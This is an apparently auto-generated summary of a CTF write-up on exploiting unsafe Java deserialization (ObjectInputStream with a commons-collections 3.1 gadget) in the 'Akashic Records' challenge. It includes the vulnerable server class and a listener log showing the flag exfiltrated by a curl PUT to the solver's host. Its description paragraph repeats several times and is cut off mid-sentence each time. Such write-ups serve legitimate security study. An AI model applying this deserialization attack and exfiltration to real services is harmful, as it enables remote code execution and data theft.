# akashic records

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-0BA960590C172F05`
> Repository: p4-team/ctf
> Original path: 2016-08-21-bioterra-ctf/akashic_records/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2016-08-21-bioterra-ctf/akashic_records/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** 2016 08 21 Bioterra CTF
**Difficulty:** 

## Description

ENG PL In the task we get a simple Java application to analyse. Most of the application is dedicated to setting up a REST api, however there is an interesting class: As can be seen this class exposes a raw socket connection and accepts serialized Java objects to deserialize. Deserialization of payloads from untrusted sources is a very common vulnerability, since most deserializers provide an option to run code in order to set values for transient fields. It is the case for python pickle, for java XMLDecoder and it is also for ObjectInputStream. In this case there are a few known common libraries that contain classes which can be used to invoke a shell command during deserialization. In our e

## Concept

ENG PL In the task we get a simple Java application to analyse. Most of the application is dedicated to setting up a REST api, however there is an interesting class: As can be seen this class exposes a raw socket connection and accepts serialized Java objects to deserialize. Deserialization of payloads from untrusted sources is a very common vulnerability, since most deserializers provide an option to run code in order to set values for transient fields. It is the case for python pickle, for java XMLDecoder and it is also for ObjectInputStream. In this case there are a few known common libraries that contain classes which can be used to invoke a shell command during deserialization. In our e

## Objective

Reproduce the documented solution for akashic records and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Akashic Records (Pwn, 200p)
- Akashic Records (Pwn, 200p) (command 2)
- Akashic Records (Pwn, 200p) (command 3)

## Tools

curl, python

## Phases

### analysis: Akashic Records (Pwn, 200p)

ENG PL In the task we get a simple Java application to analyse. Most of the application is dedicated to setting up a REST api, however there is an interesting class: As can be seen this class exposes a raw socket connection and accepts serialized Java objects to deserialize. Deserialization of payloads from untrusted sources is a very common vulnerability, since most deserializers provide an option to run code in order to set values for transient fields. It is the case for python pickle, for jav

```java
// Debug

package com.supersecure.rest;

import com.supersecure.control.IMainControl;
import com.supersecure.control.impl.MainControl;
import com.supersecure.model.IBook;
import com.supersecure.model.impl.Book;
import org.apache.commons.collections.list.TreeList;

import java.io.IOException;
import java.io.ObjectInputStream;
import java.net.ServerSocket;
import java.net.Socket;

public class BookAdd implements Runnable {
    private ServerSocket serverSocket = null;
    private IMainControl mainControl = null;
    // for evaluation purpose
    private final TreeList exceptionList = new TreeList();

    private void startSocket() {
        if (serverSocket != null) {
            try {
                if (!serverSocket.isClosed()) {
                    serverSocket.close();
                }
            } catch (IOException e) {
                exceptionList.add(e);
                e.printStackTrace();
            }
            serverSocket = null;
        }
        try {
            serverSocket = new ServerSocket(6666);
            if (mainControl == null) {
                mainControl = new MainControl();
            }
        } catch (IOException e) {
            exceptionList.add(e);
            e.printStackTrace();
        }
    }

    @Override
    public void run() {
        startSocket();
        while (true) {
            try {
                Socket socket = serverSocket.accept();
                (new Thread(() -> {
                    ObjectInputStream inputStream = null;
                    try {
                        inputStream = new ObjectInputStream(socket.getInputStream());
                        IBook book = (Book) inputStream.readObject();
                        mainControl.addBook(book);
                    } catch (IOException | ClassNotFoundException e) {
                        exceptionList.add(e);
                        e.printStackTrace();
                    }

                })).start();
            } catch (IOException e) {
                exceptionList.add(e);
                e.printStackTrace();
                startSocket();
            }
        }
    }
}
```

### analysis: Akashic Records (Pwn, 200p) (command 2)

ENG PL In the task we get a simple Java application to analyse. Most of the application is dedicated to setting up a REST api, however there is an interesting class: As can be seen this class exposes a raw socket connection and accepts serialized Java objects to deserialize. Deserialization of payloads from untrusted sources is a very common vulnerability, since most deserializers provide an option to run code in order to set values for transient fields. It is the case for python pickle, for jav

Documented artifact:

            commons-collections
            commons-collections
            3.1

### analysis: Akashic Records (Pwn, 200p) (command 3)

ENG PL In the task we get a simple Java application to analyse. Most of the application is dedicated to setting up a REST api, however there is an interesting class: As can be seen this class exposes a raw socket connection and accepts serialized Java objects to deserialize. Deserialization of payloads from untrusted sources is a very common vulnerability, since most deserializers provide an option to run code in order to set values for transient fields. It is the case for python pickle, for jav

Documented artifact:
Connection from [{target_ip}] port 6666 [tcp/*] accepted (family 2, sport 56867)
PUT /weirdFilename HTTP/1.1
User-Agent: curl/7.38.0
Host: ourhost.net:6666
Accept: */*
Content-Length: 45
Expect: 100-continue

<REDACTED_FLAG>

## Source

- Repository: `p4-team/ctf`
- Path: `2016-08-21-bioterra-ctf/akashic_records/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2016-08-21-bioterra-ctf/akashic_records/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
